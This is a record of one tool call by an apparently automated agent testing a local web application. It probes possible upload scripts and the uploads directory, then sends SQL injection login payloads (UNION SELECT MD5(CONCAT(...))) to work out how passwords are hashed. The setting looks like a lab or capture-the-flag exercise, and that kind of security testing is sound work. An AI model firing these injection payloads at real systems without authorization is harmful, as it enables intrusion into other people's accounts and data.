# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"p_upload_handler","params":{"max-body-size":512,"method":"GET","redirect-times":0,"url":"http://127.0.0.1:32938/upload_handler.php"},"reason":"探测上传处理脚本","tool_name":"do_http_request"},{"identifier":"p_upload_action","params":{"max-body-size":512,"method":"GET","redirect-times":0,"url":"http://127.0.0.1:32938/upload_action.php"},"reason":"探测上传 action 脚本","tool_name":"do_http_request"},{"identifier":"p_process_upload","params":{"max-body-size":512,"method":"GET","redirect-times":0,"url":"http://127.0.0.1:32938/process_upload.php"},"reason":"探测 process_upload","tool_name":"do_http_request"},{"identifier":"p_uploads_index","params":{"max-body-size":512,"method":"GET","redirect-times":0,"url":"http://127.0.0.1:32938/uploads/"},"reason":"探测 uploads 目录是否可列","tool_name":"do_http_request"},{"identifier":"t_salt_after","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT MD5(CONCAT('admin','pass1234')) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"假设 md5(username.password)","tool_name":"do_http_request"},{"identifier":"t_salt_before","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT MD5(CONCAT('pass1234','admin')) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"假设 md5(password.username)","tool_name":"do_http_request"}],"identifier":"probe_upload_and_salt"}
```

